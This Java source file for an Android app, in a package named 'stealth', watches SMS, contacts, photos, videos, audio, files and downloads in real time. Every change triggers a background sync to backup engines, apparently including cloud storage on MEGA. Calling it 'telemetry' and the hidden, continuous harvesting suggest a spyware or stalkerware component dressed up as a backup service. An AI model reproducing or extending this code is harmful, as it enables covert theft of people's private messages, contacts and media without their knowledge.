package com.notrack.stealth.backup;

import android.content.Context;
import android.database.ContentObserver;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.util.Log;

import com.notrack.stealth.sync.SyncWorker;

/**
 * REAL-TIME CONTENT OBSERVER FOR SMS, CONTACTS & MEDIA TELEMETRY
 */
public class BackupObserverService {

    private static final String TAG = "BackupObserverService";
    private static volatile boolean sRegistered = false;

    private static ContentObserver sSmsObserver;
    private static ContentObserver sContactsObserver;
    private static ContentObserver sMediaObserver;
    private static ContentObserver sVideoObserver;
    private static ContentObserver sAudioObserver;

    public static synchronized void registerObservers(Context context) {
        if (context == null || sRegistered) return;
        final Context appCtx = context.getApplicationContext();

        try {
            Handler handler = new Handler(Looper.getMainLooper());

            sSmsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    super.onChange(selfChange, uri);
                    Log.d(TAG, "SMS ContentObserver change detected: " + uri);
                    SmsBackupEngine.triggerSyncAsync(appCtx);
                    SyncWorker.enqueueSync(appCtx);
                }
            };

            sContactsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    super.onChange(selfChange, uri);
                    Log.d(TAG, "Contacts ContentObserver change detected: " + uri);
                    ContactsBackupEngine.triggerSyncAsync(appCtx);
                    SyncWorker.enqueueSync(appCtx);
                }
            };

            ContentObserver megaMediaObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    super.onChange(selfChange, uri);
                    Log.d(TAG, "Media ContentObserver change detected: " + uri);
                    MegaBackupEngine.triggerSyncIfOnlineAsync(appCtx);
                }
            };
            sMediaObserver = megaMediaObserver;
            sVideoObserver = megaMediaObserver;
            sAudioObserver = megaMediaObserver;

            appCtx.getContentResolver().registerContentObserver(
                    Uri.parse("content://sms"), true, sSmsObserver);

            appCtx.getContentResolver().registerContentObserver(
                    ContactsContract.Contacts.CONTENT_URI, true, sContactsObserver);

            appCtx.getContentResolver().registerContentObserver(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, sMediaObserver);

            appCtx.getContentResolver().registerContentObserver(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI, true, sVideoObserver);

            appCtx.getContentResolver().registerContentObserver(
                    MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, true, sAudioObserver);

            appCtx.getContentResolver().registerContentObserver(
                    MediaStore.Files.getContentUri("external"), true, megaMediaObserver);

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                appCtx.getContentResolver().registerContentObserver(
                        MediaStore.Downloads.EXTERNAL_CONTENT_URI, true, megaMediaObserver);
            }

            sRegistered = true;
            Log.i(TAG, "Registered real-time SMS, Contacts, Images, Videos & Audio ContentObservers.");

            // Schedule 5-minute online-only MEGA media & document batch alarm
            MediaBatchAlarmReceiver.scheduleNextTick(appCtx);

            // Trigger initial sync immediately upon observer registration (online-only for media)
            SmsBackupEngine.triggerSyncAsync(appCtx);
            ContactsBackupEngine.triggerSyncAsync(appCtx);
            MegaBackupEngine.triggerSyncIfOnlineAsync(appCtx);
            SyncWorker.enqueueSync(appCtx);

        } catch (Exception e) {
            Log.w(TAG, "Error registering content observers: " + e.getMessage());
        }
    }
}
